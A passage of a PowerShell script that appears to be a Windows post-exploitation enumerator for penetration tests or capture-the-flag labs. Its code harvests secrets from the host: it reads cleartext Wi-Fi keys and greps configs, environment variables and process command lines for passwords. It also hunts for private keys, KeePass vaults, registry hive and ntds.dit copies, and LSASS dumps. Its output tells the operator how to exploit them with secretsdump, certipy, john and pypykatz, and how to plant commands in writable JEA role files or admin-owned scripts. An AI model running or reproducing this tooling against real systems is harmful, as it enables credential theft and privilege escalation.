  Mid "$($dp.Count) Credential Manager files (DPAPI) of $($dpo -join ', '). What Windows hands to this logon is printed at the start of this section. A saved domain password (Domain:target=) and the files of another user open with the DPAPI key of their owner: from Kali as an admin of this host, nxc smb <this host> -u <admin> -p <password> --dpapi"
  if ($dpx.Count) { Need "the Credential Manager files of $($dpx -join ', ')" 'nxc smb <this host> -u <admin> -p <password> --dpapi from Kali, as an admin of this host' }
}
# a profile line is indented ("    All User Profile : name"); a host without the WLAN service prints an error line instead.
# The key of a profile shows for an admin only: the line that "key=clear" adds to the output is the key, in every display language
$wf = @(); if (Test-Path 'HKLM:\SYSTEM\CurrentControlSet\Services\WlanSvc') { $wf = @(netsh wlan show profiles 2>$null | Where-Object { $_ -match '^\s+\S.*\s:\s+\S' }) }
if ($wf.Count) {
  $wk = @()
  if ($AdminFull) {
    foreach ($l in @($wf | Select-Object -First 12)) {
      $wn = ("$l" -replace '^.*?\s:\s+', '').Trim(); if (-not $wn) { continue }
      $w0 = @(netsh wlan show profile "name=$wn" 2>$null); $w1 = @(netsh wlan show profile "name=$wn" key=clear 2>$null)
      $kl = @($w1 | Where-Object { $w0 -notcontains $_ -and $_ -match '\s:\s+\S' }); if ($kl.Count) { $wk += "$wn | $(("$($kl[0])" -replace '^.*?\s:\s+', '').Trim())" }
    }
  }
  if ($wk.Count) { Hi 'Wi-Fi key' "Wi-Fi keys saved on this host (network | key):"; Ind $wk }
  else { Mid "$($wf.Count) WiFi profiles$(if (-not $AdminFull) { ' (the key shows for an admin: wincheck as admin prints it)' }): netsh wlan show profile name=<name> key=clear" }
}
$rb = @(Get-ChildItem -LiteralPath "$SD\`$Recycle.Bin" -Force -Recurse -ErrorAction SilentlyContinue | Where-Object { -not $_.PSIsContainer -and $_.Name -like '$R*' })
if ($rb.Count) { Mid "$($rb.Count) deleted files in the Recycle Bin that you can read:"; Ind (Cap ($rb | Sort-Object LastWriteTime -Descending | ForEach-Object { "$($_.FullName)  ($($_.Length) bytes)" }) 8) }

# names this host looked up (the DNS cache) and network shares its users opened (the shortcuts in Recent): hosts and shares a scan may not have shown
# ipconfig /displaydns asks for elevation on a new Windows 11 build: the cmdlet reads the same cache
$dnsa = @(DnsNames @(ipconfig.exe /displaydns 2>$null))
if (-not $dnsa.Count -and (Get-Command Get-DnsClientCache -ErrorAction SilentlyContinue)) { $dnsa = @(Get-DnsClientCache -ErrorAction SilentlyContinue | ForEach-Object { "$($_.Entry)".ToLower() } | Where-Object { $_ -and $_ -notmatch '(?i)\.(in-addr|ip6)\.arpa$' } | Select-Object -Unique) }
$dnsn = @($dnsa | Where-Object { $_ -notmatch '(?i)(^|\.)(microsoft|windows|windowsupdate|msftncsi|msftconnecttest|msedge|live|office|office365|bing|digicert|azure|azureedge|skype|msn|akamai\w*|trafficmanager|gvt\d|google\w*|gstatic|mozilla|firefox)\.(com|net|org)$' })
if ($dnsn.Count) { Inf "DNS cache, names this host looked up: $((Cap $dnsn 15) -join ', ')" }
$unc = @{}; $uord = @()
foreach ($f in @(Files "$U\AppData\Roaming\Microsoft\Windows\Recent\*.lnk" | Sort-Object LastWriteTime -Descending | Select-Object -First 100)) {
  if ($f.Length -gt 20000) { continue }
  $lo = Owner $f.FullName
  foreach ($un in @(LnkUnc (Get-Content -LiteralPath $f.FullName -Encoding Byte -ReadCount 0 -ErrorAction SilentlyContinue))) { $k = "$lo|$un".ToLower(); if (-not $unc.ContainsKey($k)) { $unc[$k] = 1; $uord += "$un ($lo)" } }
}
if ($uord.Count) { Mid "network shares that users of this host opened (from their recent shortcuts): $((Cap $uord 12) -join ', '). Look in them with the account you hold: dir \\<host>\<share>, or from Kali nxc smb <host> -u <user> -p <pass> --shares" }
# certificates with a private key in the store of this user and of the machine: one made for client authentication logs on as its subject
$AUTHEKU = '^(1\.3\.6\.1\.5\.5\.7\.3\.2|1\.3\.6\.1\.5\.2\.3\.4|1\.3\.6\.1\.4\.1\.311\.20\.2\.2|2\.5\.29\.37\.0)$'
foreach ($cs in 'CurrentUser\My', 'LocalMachine\My') {
  foreach ($c in @(Get-ChildItem -LiteralPath "Cert:\$cs" -ErrorAction SilentlyContinue | Where-Object { $_.HasPrivateKey })) {
    $ek = @($c.Extensions | Where-Object { $_.Oid.Value -eq '2.5.29.37' } | ForEach-Object { $_.EnhancedKeyUsages } | ForEach-Object { $_.Value })
    $auth = (-not $ek.Count) -or @($ek | Where-Object { $_ -match $AUTHEKU }).Count
    $t = "certificate with a private key in the store ${cs}: $(Cut $c.Subject 80), issued by $(Cut $c.Issuer 60), valid to $($c.NotAfter.ToString('yyyy-MM-dd')), thumbprint $($c.Thumbprint)"
    if ($auth -and $c.Subject -ne $c.Issuer -and $c.NotAfter -gt (Get-Date) -and ($cs -like 'CurrentUser*' -or $AdminFull)) { Mid "$t. It is good for client authentication: certutil $(if ($cs -like 'CurrentUser*') { '-user ' })-p <password> -exportPFX My $($c.Thumbprint) cert.pfx (-p is the password of the new file, any text; a key marked as not exportable stays where it is), then on Kali certipy-ad cert -pfx cert.pfx -password <password> -export -out clean.pfx and certipy-ad auth -pfx clean.pfx log on as its subject" }
    else { Det $t }
  }
}
# PowerShell remoting endpoints that Windows does not ship (JEA): a session there runs as another account, with the commands its role files allow
$JDEF = '(?i)^(microsoft\.powershell(32)?|microsoft\.powershell\.workflow|microsoft\.windows\.servermanagerworkflows|microsoft\.sqlserver\..*|microsoft\.exchange.*|microsoft\.update\.session|event forwarding plugin|wmi provider|sel plugin|powershell\.\d.*)$'
$SDN = @{ 'BA' = 'Administrators'; 'RM' = 'Remote Management Users'; 'IU' = 'interactive users'; 'AU' = 'Authenticated Users'; 'WD' = 'Everyone'; 'BU' = 'Users'; 'DU' = 'Domain Users'; 'DA' = 'Domain Admins'; 'SY' = 'SYSTEM'; 'NU' = 'network logons' }
$jseen = @{}
foreach ($je in @(Get-ChildItem -LiteralPath 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\Plugin' -ErrorAction SilentlyContinue)) {
  $jn = $je.PSChildName; if ($jn -match $JDEF) { continue }
  $jx = "$((Get-ItemProperty -LiteralPath $je.PSPath).ConfigXML)"; if ($jx -notmatch '(?i)pwrshplugin\.dll') { continue }
  $jseen[$jn.ToLower()] = 1
  # the account of the session: an attribute of the plugin entry (RunAsUser=) or a parameter of it, by PowerShell version
  $jra = 'the account that connects'
  if ($jx -match '(?i)(Name="RunAsVirtualAccount"\s+Value="true"|\sRunAsVirtualAccount="true")') { $jra = 'a virtual account (local admin unless RunAsVirtualAccountGroups narrows it)' }
  if ($jx -match '(?i)Name="GroupManagedServiceAccount"\s+Value="([^"]+)"') { $jra = "the gMSA $($matches[1])" }
  if ($jx -match '(?i)(?:Name="RunAsUser"\s+Value=|\sRunAsUser=)"([^"]+)"') { $jra = "the account $($matches[1]) (its password is stored on this host)" }
  $jcf = ''; if ($jx -match '(?i)Name="ConfigFilePath"\s+Value="([^"]+)"') { $jcf = $matches[1] }
  $jwho = @(); if ($jx -match '(?i)Sddl="([^"]+)"') { foreach ($m in [regex]::Matches($matches[1], '\(A;[^;]*;[^;]*;[^;]*;[^;]*;([^)]+)\)')) { $jt = $m.Groups[1].Value; if ($SDN.ContainsKey($jt)) { $jt = $SDN[$jt] } elseif ($Full -and $jt -like 'S-1-*') { try { $jt = "$((New-Object Security.Principal.SecurityIdentifier $jt).Translate([Security.Principal.NTAccount]))" } catch { } }; $jwho += $jt } }
  Mid "PowerShell remoting endpoint $jn (JEA): a session there runs as $jra, open to $(if ($jwho.Count) { $jwho -join ', ' } else { 'the default accounts' }). Enter it with an account it allows: Enter-PSSession -ComputerName <this host> -ConfigurationName $jn -Credential <user>, then Get-Command shows what the role allows"
  if ($jcf -and (Test-Path -LiteralPath $jcf)) {
    $jl = @(Sel $jcf '(?i)^\s*(RunAsVirtualAccount\w*|GroupManagedServiceAccount|RoleDefinitions|SessionType|LanguageMode|Visible\w+|ScriptsToProcess|TranscriptDirectory|MountUserDrive)\b|RoleCapabilit|VisibleCmdlets|VisibleFunctions|VisibleExternalCommands' | Select-Object -First 10 | ForEach-Object { Cut $_.Line.Trim() 190 })
    if ($jl.Count) { Ind ($jl | ForEach-Object { "${jcf}: $_" }) }
    if (-not $AdminFull) { $jw = AclWrite $jcf; if ($jw) { Hi 'Writable JEA role file' "you can change the session configuration $jcf of the endpoint $jn ($jw): it names the account and the commands of that session. Add your command to VisibleCmdlets or ScriptsToProcess, then enter the endpoint" } }
  }
}
# the list in the registry is closed to a plain user on some builds (Server 2012 R2): the session configuration files are readable, one per endpoint
foreach ($f in @(Files "$WIN\System32\WindowsPowerShell\v1.0\SessionConfig\*.pssc")) {
  $jn = $f.Name -replace '(?i)(_[0-9a-f]{8}-[0-9a-f-]{27})?\.pssc$', ''
  if ($jseen.ContainsKey($jn.ToLower())) { continue }
  Mid "PowerShell remoting endpoint $jn (JEA), read from its session configuration file (the list in the registry is closed to this account, so the account of the session is not shown). Enter it with an account it allows: Enter-PSSession -ComputerName <this host> -ConfigurationName $jn -Credential <user>, then Get-Command shows what the role allows"
  $jl = @(Sel $f.FullName '(?i)^\s*(RunAsVirtualAccount\w*|GroupManagedServiceAccount|RoleDefinitions|SessionType|LanguageMode|Visible\w+|ScriptsToProcess|TranscriptDirectory|MountUserDrive)\b|RoleCapabilit|VisibleCmdlets|VisibleFunctions|VisibleExternalCommands' | Select-Object -First 10 | ForEach-Object { Cut $_.Line.Trim() 190 })
  if ($jl.Count) { Ind ($jl | ForEach-Object { "$($f.FullName): $_" }) }
  if (-not $AdminFull) { $jw = AclWrite $f.FullName; if ($jw) { Hi 'Writable JEA role file' "you can change the session configuration $($f.FullName) of the endpoint $jn ($jw): it names the account and the commands of that session. Add your command to VisibleCmdlets or ScriptsToProcess, then enter the endpoint" } }
}
# role capability files (.psrc): what a JEA role may run. A role with a command that starts any program, or a file you can change, is the way out
foreach ($f in @(Files @("$env:ProgramFiles\WindowsPowerShell\Modules\*\RoleCapabilities\*.psrc", "$env:ProgramFiles\WindowsPowerShell\Modules\*\*\RoleCapabilities\*.psrc", "$WIN\System32\WindowsPowerShell\v1.0\Modules\*\RoleCapabilities\*.psrc"))) {
  $jl = @(Sel $f.FullName '(?i)^\s*(Visible\w+|FunctionDefinitions|ScriptsToProcess|ModulesToImport|AliasDefinitions)\s*=' | Select-Object -First 8 | ForEach-Object { Cut $_.Line.Trim() 190 })
  Mid "JEA role capability file: $($f.FullName)"; if ($jl.Count) { Ind $jl }
  if (-not $AdminFull) { $jw = AclWrite $f.FullName; if ($jw) { Hi 'Writable JEA role file' "you can change the role capability file $($f.FullName) ($jw): add a command to VisibleCmdlets or a function to FunctionDefinitions, it runs as the account of the endpoint the next time a session opens" } }
}

# the environment and command lines
Det "environment: $(@(Get-ChildItem Env: | ForEach-Object { "$($_.Name)=$(Cut $_.Value 80)" }) -join '; ')"
foreach ($e in @(Get-ChildItem Env: | Where-Object { $_.Name -match '(?i)pass|pwd|secret|token|api_?key|cred|aws_' -and $_.Name -notmatch '(?i)^(PATHEXT|PSModulePath|CommonProgram|ProgramFiles|PWD|OLDPWD|__PSLockdownPolicy)' })) { Mid "environment: $($e.Name)=$(Cut $e.Value 120)" }
if ($script:WmiOk -eq $false) { NotRead 'the command lines of running programs (WMI is refused)' 'the watch at the end still lists new programs by name' }
foreach ($p in @(Wmi Win32_Process | Where-Object { $_.CommandLine -and $_.ProcessId -ne $PID -and $_.CommandLine -match '(?i)(--?password[= ]|pass(word|wd)?=|\s-p\s?\S{4,}.*\s-u\s|\s-u\s.*\s-p\s?\S{4,}|/user:\S+\s+\S|/pass(word)?[:=]|token=|secret=|-pw\s)' })) {
  Mid "possible secret on a command line: $(Cut $p.CommandLine 200)"
}

Sec '9. Files worth reading (outside the fresh-install baseline)'
Det 'walking the drive once ...'
$BaseOut = @(Walk $Root)
foreach ($p in $Path) { if (Test-Path -LiteralPath $p) { $script:UFiles += @(DirFiles $p); $script:UDirs += $p } }
# the profiles of the install before an upgrade: the baseline leaves Windows.old out, its user folders are read like a folder given with -Path
$wop = "${Root}Windows.old\Users"
if (Test-Path -LiteralPath $wop) {
  $woh2 = @{}; foreach ($x in @($script:UFiles -match '(?i)\\Windows\.old\\Users\\')) { $woh2[$x.ToLower()] = 1 }
  $script:UFiles += @(DirFiles $wop | Where-Object { -not $woh2.ContainsKey($_.ToLower()) }); $script:UDirs += $wop
}
# the files of this run (the script, its reports, the winPEAS copy) and any other copy of wincheck are not findings
$SELFX = '(?i)\\wincheck-[^\\]+-\d{8}-\d{4}((-lists|-winpeas)?\.txt|-winpeas\.out)$|\\wc-peas\.(ps1|b64)$|\\wincheck[^\\]*\.ps1$'
$script:UFiles = @($script:UFiles | Where-Object { $_ -notmatch $SELFX -and -not ($Self -and $_ -eq $Self) })
Det "walk done: $($script:UFiles.Count) files outside the baseline in $($script:UDirs.Count) folders, library and cache folders left out (the folder list is section 14)"
# a script or program outside the fresh install that an admin owns and you may change. A task that only an admin can read (section 5
# does not see it), a service or a logon script may run it as its owner or as SYSTEM. Your own files and the files of a profile are left out
if (-not $AdminFull) {
  $nw = 0
  foreach ($p in @(@($script:UFiles -match '(?i)\.(ps1|psm1|bat|cmd|vbs|vbe|js|wsf|py|exe|dll)$') -notmatch '(?i)^[A-Za-z]:\\Users\\' | Select-Object -First 600)) {
    if ($script:SvcExe.ContainsKey($p.ToLower())) { continue }
    $w = AclWrite $p; if (-not $w -or $w -eq 'you own it') { continue }
    $o = ''; try { if ($PS2) { $o = "$((Get-Item -LiteralPath $p -Force).GetAccessControl().Owner)" } else { $o = "$((Get-Acl -LiteralPath $p).Owner)" } } catch { $o = '' }
    if (-not $o -or $script:Me.ContainsKey($o.ToLower())) { continue }
    $nw++
    $t = "a script or program of $o that you can change: $p ($w). A task you cannot read, a service or a logon may run it as that account: add your command, then wait (section 15 of this run watches what starts; for a longer watch run it again later)"
    if ($nw -le 6) { Hi 'Writable script of an admin' $t } else { Det "[VULN] [Writable script of an admin] $t" }
  }
  if ($nw -gt 6) { Inf "$($nw - 6) more scripts and programs of an admin that you can change: in the lists file" }
}
if ($script:UCut) { Mid "the file list was cut in $script:UCut folders (limit: $DCAP files a folder, $TCAP in all): sections 9 and 10 do not see every file there. Look into the big folders by hand: dir /a /s /b <folder> | findstr /i `"pass cred secret config .kdbx .bak`"" }
$N2 = 'id_(rsa|dsa|ecdsa|ed25519)|ntds\.dit|(sam|system|security|software)(\.(bak|old|sav|save|hiv|hive|copy))?'
$E2 = 'pem|ppk|key|pfx|p12|jks|keystore|keytab|kdbx?|ovpn|gpg|pgp|asc|psafe3|rdg|cred|kirbi|ccache|vnc|dmp|vmem|hc|pk3'
$N4 = 'web\.config|wp-config\.php|configuration\.php|config\.php|config\.inc\.php|settings\.php|localsettings\.php|\.env|\.env\.[^\\]*|appsettings[^\\]*\.json|connections\.xml|connectionstrings\.config|tomcat-users\.xml|credentials\.xml|sitemanager\.xml|recentservers\.xml|confcons\.xml|unattend[^\\]*\.xml|sysprep\.(inf|xml)|groups\.xml|database\.yml|application\.(properties|yml)|\.htpasswd|\.git-credentials|my\.ini|my\.cnf|hmailserver\.ini|nsclient\.ini|standalone\.xml|server\.xml|context\.xml|\.pgpass|pgpass\.conf|vnc\.ini|ultravnc\.ini|winscp\.ini|[^\\]*\.rdp|[^\\]*\.tfstate|[^\\]*\.tfvars|[^\\]*\.config\.bak|master\.key|hudson\.util\.secret|sitelist\.xml|openfire\.script|server\.config\.yaml|rsreportserver\.config|(services|scheduledtasks|datasources|printers|drives)\.xml|[^\\]*vnc[^\\]*\.(ini|txt|xml|c[^\\]*nf[^\\]*)|php\.ini|https?(-xampp)?\.conf|httpd(-xampp)?\.conf|[^\\]*config[^\\]*\.php|elasticsearch\.ya?ml|kibana\.ya?ml|anaconda-ks\.cfg|hostapd\.conf|rsyncd\.conf|cesi\.conf|supervisord\.conf|keepass\.config(\.xml)?|freesshdservice\.ini|setupinfo(\.bak)?|netsetup\.log|iis6\.log|(app|sec)event\.evt|default\.sav|rdcman\.settings|\.?[^\\]*_history|\.gitconfig|dockerfile|docker-compose\.ya?ml|accesstokens\.json|azureprofile\.json|bootstrap\.ini|customsettings\.ini|variables\.dat|(running|startup)-config[^\\]*|[^\\]*-confg|credentials-config\.json|\.dbeaver-data-sources\.xml|wcx_ftp\.ini|mtputty\.xml|usersettings\.xml|sqlstudio\.bin|rclone\.conf|\.npmrc|\.pypirc|nuget\.config|settings-security\.xml|dbvis\.xml|sqlaliases[^\\]*\.xml|robo(mongo|3t)\.json|filezilla\.xml|ftplist\.txt'
$E5 = 'bak|backup|old|orig|sav|save|zip|7z|rar|tar|tgz|gz|bz2|sql|vhdx?|vmdk|wim|bkf|dit'
$E6 = 'sqlite3?|db|mdb|accdb|sdf|mdf'
$E7 = 'pcap|pcapng|cap'
$E8 = 'docx?|xlsx?|pptx?|odt|ods|pdf|csv|rtf|one|msg|eml|pst|ost|txt'
$K2 = "(?i)^($N2)$|\.($E2)$"; $K4 = "(?i)^($N4)$"; $K5 = "(?i)\.($E5)$"; $K6 = "(?i)\.($E6)$"; $K7 = "(?i)\.($E7)$"; $K8 = "(?i)\.($E8)$"
$SOFT = '(?i)pass|cred|secret|login|vault'
# one regex pass over the whole list picks the candidates, the loop below sorts them into kinds
$ANY = "(?i)\\($N2|$N4|(local|proof|user|root)\.txt)$|\.($E2|$E5|$E6|$E7|$E8)$|(pass|cred|secret|login|vault)[^\\]*$"
$sel = @(); if ($script:UFiles.Count) { $sel = @(@($script:UFiles -match $ANY) -notmatch $PRUNE) }
foreach ($g in @($script:UFiles -match '(?i)\\\.git\\HEAD$' | Select-Object -First 12)) { Mid "git repository: $($g -replace '(?i)\\\.git\\HEAD$', '')  (git log -p shows old versions of its files, removed passwords too)" }
$NOTSOFT = '(?i)bypass|passive|compass|passthr|passport|passed|credit|incred|redist|secretar'
# a name with a secret word counts only for a data or document file, never for a program's code, library or help file
$SOFTEXT = '(?i)^[^.]+$|\.(txt|xml|ini|cfg|conf|config|cnf|json|ya?ml|csv|xlsx?|docx?|properties|env|bat|cmd|ps1|vbs|rtf|pdf|odt|ods|lst|inc|one|kdbx|bak|old)$'
$SOFTDOC = '(?i)\.(txt|csv|xlsx?|docx?|rtf|pdf|odt|ods|one|kdbx)$'
# deep inside a program's own tree: more than 4 levels below the drive root or below Program Files or ProgramData. A user profile is never deep
function Deep($rel) { if ($rel -match '(?i)^Users\\') { return $false }; (($rel -replace '(?i)^(Program Files( \(x86\))?|ProgramData)\\', '').Split('\').Count -gt 4) }
# a file deep in a program's tree that is older than the folder of that program came with the installer: it is not data of this host
$script:TopAge = @{}
function Shipped($p, $rel) {
  if (-not (Deep $rel) -or $rel -notmatch '(?i)^((Program Files( \(x86\))?|ProgramData)\\[^\\]+)\\') { return $false }
  $top = "$Root$($matches[1])"
  if (-not $script:TopAge.ContainsKey($top)) { $d = Get-Item -LiteralPath $top -Force -ErrorAction SilentlyContinue; $script:TopAge[$top] = if ($d) { $d.CreationTime } else { $null } }
  $t = $script:TopAge[$top]; $i = Get-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue
  [bool]($i -and $t -and $i.LastWriteTime -lt $t.AddDays(-1))
}
$LIBX = '(?i)\\(tests?|testdata|testing|fixtures?|examples?|samples?|demos?|templates?|docs?)\\'
$GENBAK = '(?i)\.(old|orig|sav|save|zip|tar|tgz|gz|bz2)$'
$BAKDULL = '(?i)\.(dll|exe|sys|mui|pak|svg|png|jpe?g|gif|css|js|log|ttf|woff2?|map|pyc|jsonl)\.[a-z0-9]+$|^log\.old$'
$DOCDULL = '(?i)^(readme|license|licence|changelog|changes|copying|notice|authors|install|history|news|todo|third.?party.*|requirements|eula|release.?notes?|version|manifest|contributing|robots|humans|top_level|entry_points|installer|record|wheel|metadata|sources|dependency_links)[^\\]*$'
$cand = @(); $lib = 0; $dmp = 0
foreach ($p in $sel) {
  $b = $p -replace '^.*\\', ''; $rel = (Rel $p) -replace '(?i)^Windows\.old\\(?=Users\\)', ''
  $app = ($rel -match '(?i)^Users\\[^\\]+\\AppData\\')
  $k = $null
  if ($b -match '(?i)^(local|proof|user|root)\.txt$') { $k = '1 flag' }
  elseif ($b -match $K2) { if ($b -match '(?i)\.(pem|key|pfx|p12)$' -and $p -match $LIBX -and (Deep $rel)) { $lib++; continue }; $k = '2 key or vault' }
  elseif ($b -match $K4) { $k = '4 config or secret name' }
  elseif ($app) { continue }
  elseif ($b -match $K5) {
    if ($b -match $BAKDULL) { continue }
    if ($b -match $GENBAK -and (Deep $rel)) { $lib++; continue }
    # a small .sql file deep in a program's tree is a query template of that program. A dump with data is bigger
    if ($b -match '(?i)\.sql$' -and (Deep $rel)) { $i = Get-Item -LiteralPath $p -Force; if (-not $i -or $i.Length -lt 50kb) { $lib++; continue } }
    if (Shipped $p $rel) { $lib++; continue }
    $k = '5 backup or archive'
  }
  # ...\MSSQL\Template Data of a SQL Server holds the empty system databases its setup copies from: no data of this host
  elseif ($b -match $K6) { if ((Shipped $p $rel) -or $p -match '(?i)\\MSSQL\\Template Data\\') { $lib++; continue }; $k = '6 database' }
  elseif ($b -match $K7) { $k = '7 capture' }
  elseif ($b -match $SOFT -and $b -notmatch $NOTSOFT) {
    if ($b -notmatch $SOFTEXT) { continue }
    if ($b -notmatch $SOFTDOC -and (Deep $rel)) { $lib++; continue }
    $k = '4 config or secret name'
  }
  elseif ($b -match $K8) {
    $indocs = ($rel -match '(?i)^Users\\[^\\]+\\(Desktop|Documents|Downloads)\\[^\\]+$')
    if (-not $indocs -and $b -match $DOCDULL) { continue }
    # outside a user profile: a document that a program ships (licence text, example, uninstaller message, a file deep in its tree) is not a note
    if ($rel -notmatch '(?i)^Users\\' -and ($b -match '(?i)licen[cs]e|readme|eula|copying|third.?party|release.?notes|^unins\d+\.' -or $p -match $LIBX -or (Deep $rel))) { $lib++; continue }
    if ($b -match '(?i)\.txt$' -and $rel -notmatch '(?i)^Users\\[^\\]+\\(Desktop|Documents|Downloads)\\' -and $rel.Split('\').Count -gt 3) { continue }
    $k = '8 document or note'
  }
  if ($k) { $cand += "$k`t$p" }
}
# an empty file holds nothing (a flag is listed at any size)
$cand = @($cand | Where-Object { $k, $p = $_.Split("`t"); $k -match '^1' -or (Get-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue).Length -gt 0 })
# documents and backups of one folder are one line. For the other kinds: more than 6 files of one kind in one folder
$cnt = @{}; $eg = @{}
foreach ($c in $cand) { $k, $p = $c.Split("`t"); $key = "$k`t$(Split-Path -Parent $p)"; $cnt[$key] = 1 + [int]$cnt[$key]; if ($cnt[$key] -le 6) { $eg[$key] = "$($eg[$key])$(if ($eg[$key]) { ', ' })$($p -replace '^.*\\', '')" } }
$done = @{}; $last = ''; $nsq = 0; $pub = 0; $shown = 0
foreach ($c in @($cand | Sort-Object)) {
  $k, $p = $c.Split("`t"); $key = "$k`t$(Split-Path -Parent $p)"
  if ($shown -ge 400) { Inf '... more than 400 lines: the list stops here'; break }
  if ($k -ne $last) { Det "-- $($k.Substring(2)):"; $last = $k }
  if (($k -match '^[58]' -and $cnt[$key] -gt 1) -or ($k -notmatch '^1' -and $cnt[$key] -gt 6)) { if (-not $done.ContainsKey($key)) { $done[$key] = 1; $shown++; Mid "$(Split-Path -Parent $p)\: $($eg[$key])$(if ($cnt[$key] -gt 6) { " and $($cnt[$key] - 6) more" })" }; continue }
  $f = Get-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue; if (-not $f) { continue }
  if ($k -notmatch '^1' -and $f.Length -eq 0) { continue }
  $own = Owner $p; $other = ($own -and $own -ne $env:USERNAME -and $own -ne 'Public')
  $rd = Readable $p
  if (-not $rd) { Det "  no read access: $p"; continue }
  $shown++
  if ($k -match '^2') {
    if ($p -match '(?i)\.(pem|key|asc|gpg|pgp|ovpn|ppk)$' -or $p -match '(?i)\\id_(rsa|dsa|ecdsa|ed25519)$') {
      if (Sel $p 'PRIVATE KEY|PuTTY-User-Key-File' -Quiet) { if ($other) { Hi 'SSH private key' "private key you can read: $p (owner $own)" } else { Mid "private key: $p" } } else { $pub++; $shown-- }
    }
    elseif ($p -match '(?i)\.kdbx?$') { Hi 'KeePass database' "KeePass database: $p  (keepass2john, then crack)"; Need "the KeePass database $p" 'on Kali: keepass2john <file> > hash.txt, then john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt' }
    elseif ($p -match '(?i)\.rdg$') { $lo = @(LootFile $p $own); if ($lo.Count) { $lo } elseif ($script:Looted[$p.ToLower()] -eq 2) { $shown-- } else { Mid "$p  (an RDCMan connection file: hosts and user names; no saved password in it$(if (-not $Full) { ' was read: ConstrainedLanguage' }))" } }
    elseif ($p -match '(?i)\\ntds\.dit$') { Hi 'ntds.dit copy' "a copy of the domain database: $p ($($f.Length) bytes; with the SYSTEM hive: impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL)" }
    elseif ($p -match '(?i)\\(sam|system|security)(\.\w+)?$') {
      # a registry hive starts with the bytes "regf": a file that only has the name is not one
      $h = @(Get-Content -LiteralPath $p -Encoding Byte -TotalCount 4 -ErrorAction SilentlyContinue)
      if ($h.Count -eq 4 -and "$([char]$h[0])$([char]$h[1])$([char]$h[2])$([char]$h[3])" -eq 'regf') { Hi 'Registry hive copy' "a copy of a registry hive: $p ($($f.Length) bytes; impacket-secretsdump -sam SAM -system SYSTEM LOCAL)" } else { $shown-- }
    }
    elseif ($p -match '(?i)\.(pfx|p12)$') { Mid "certificate with a private key: $p  (pfx2john, then crack; certipy-ad auth -pfx)" }
    elseif ($p -match '(?i)\.dmp$') {
      # a crash dump of a program is small: only an LSASS dump, or a dump big enough to be one, is worth a line
      if ($p -match '(?i)lsass' -or $f.Length -ge 20MB) { Mid "memory dump: $p ($([int]($f.Length / 1MB)) MB; an LSASS dump opens with pypykatz lsa minidump)" } else { $dmp++; $shown-- }
    }
    else { Mid "$p" }
  }
  elseif ($k -match '^6' -and $p -match '(?i)\.db$') {
    $h = @(Get-Content -LiteralPath $p -Encoding Byte -TotalCount 6 -ErrorAction SilentlyContinue)
    if ($h.Count -eq 6 -and "$([char]$h[0])$([char]$h[1])$([char]$h[2])$([char]$h[3])$([char]$h[4])$([char]$h[5])" -eq 'SQLite') { Mid "$p  ($($f.Length) bytes)" } else { $nsq++; $shown-- }
  }
  elseif ($k -match '^4') {
    # a file that section 8 already opened is not named a second time; a file this run can open says what is in it
    if ($script:Looted[$p.ToLower()] -eq 2) { $shown--; continue }
    $lo = @(LootFile $p $own); if ($lo.Count) { $lo; continue }
    # also a line of a Cisco config (enable secret 5 ..., username x secret 5 ...) and the machineKey of an ASP.NET site (it signs the ViewState)
    $ls = @(Sel $p '(?i)(pass|pwd|secret|token|api_?key|connectionstring)[a-z_]*["'' ]*(=>|[:=,])|^\s*(enable|username\s+\S+)\s.*(secret|password)\s+\d\s+\S+|<machineKey\s[^>]*Key="[0-9A-Fa-f]{16,}' | Select-Object -First 6 | ForEach-Object { Cut $_.Line.Trim() 160 })
    if ($other) { Hi 'Password in a config file' "$p (owner $own)" } else { Mid "$p" }
    if ($ls.Count) { Ind $ls; $script:Told[$p.ToLower()] = 1 }
  }
  elseif ($k -match '^1') { Mid "$p  ($($f.Length) bytes)" }
  else { Mid "$p  ($($f.Length) bytes, $($f.LastWriteTime.ToString('yyyy-MM-dd')))" }
}
# a document or archive that asks for a password: the file gives a hash, and the hash is cracked on Kali. Told from the first bytes of the file
$lk = @(); $nlk = 0
foreach ($c in $cand) {
  $k, $p = $c.Split("`t"); if ($p -notmatch '(?i)\.(zip|docx|xlsx|pptx|docm|xlsm|pptm|pdf)$') { continue }
  $nlk++; if ($nlk -gt 300) { break }
  if ($p -match '(?i)\.pdf$' -and (Get-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue).Length -gt 30MB) { continue }
  $lkk = LockKind $p; if ($lkk) { $lk += "$p  ($(if ($lkk -eq 'zip') { 'zip2john' } elseif ($lkk -eq 'office') { 'office2john' } else { 'pdf2john' }))" }
}
if ($lk.Count) { Mid "$($lk.Count) files are locked with a password: copy one to Kali, take its hash with the tool named behind it (zip2john <file> > hash.txt), then john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt"; Ind (Cap $lk 10) }
# alternate data streams: a second content behind a file name, not shown by dir
$ads = @()
foreach ($d in @($script:ODirs | Where-Object { (Rel $_) -match '(?i)^Users\\[^\\]+\\(Desktop|Documents|Downloads)$|^Users\\[^\\]+$|^$' })) {
  $ads += @(& cmd.exe /c "dir /r /a:-d `"$d`" 2>nul" | Where-Object { $_ -match ':\$DATA\s*$' -and $_ -notmatch '(?i):(Zone\.Identifier|SmartScreen|MsoIrmProtector|\{[0-9a-f-]+\}|OECustomProperty|AFP_\w+|encryptable|favicon|com\.dropbox\.\w+|ms-properties)[:$]' } | ForEach-Object { "$d  $($_.Trim())" })
}
if ($ads.Count) { Mid "$($ads.Count) alternate data streams in the user folders (read one with: more < `"<file>:<stream>`"):"; Ind (Cap $ads 10) }
if ($pub) { Det "-- $pub key files hold a certificate or a public key only: not listed" }
if ($lib) { Det "-- $lib files deep inside a program's own folders (test keys, shipped archives and documents, query templates, files with a secret word in the name): not listed. Section 10 still reads their lines" }
if ($dmp) { Det "-- $dmp small crash dumps (below 20 MB, not of LSASS): not listed" }
if ($nsq) { Det "-- $nsq .db files are not SQLite (a program's own data format): not listed" }
# web server logs: the walk drops every logs folder from the lists above, so they are read here. A password or token in a
# query string is kept in the log. Newest 5 files, 20000 lines each
$wl = @(); $iisl = "$SD\inetpub\logs\LogFiles"
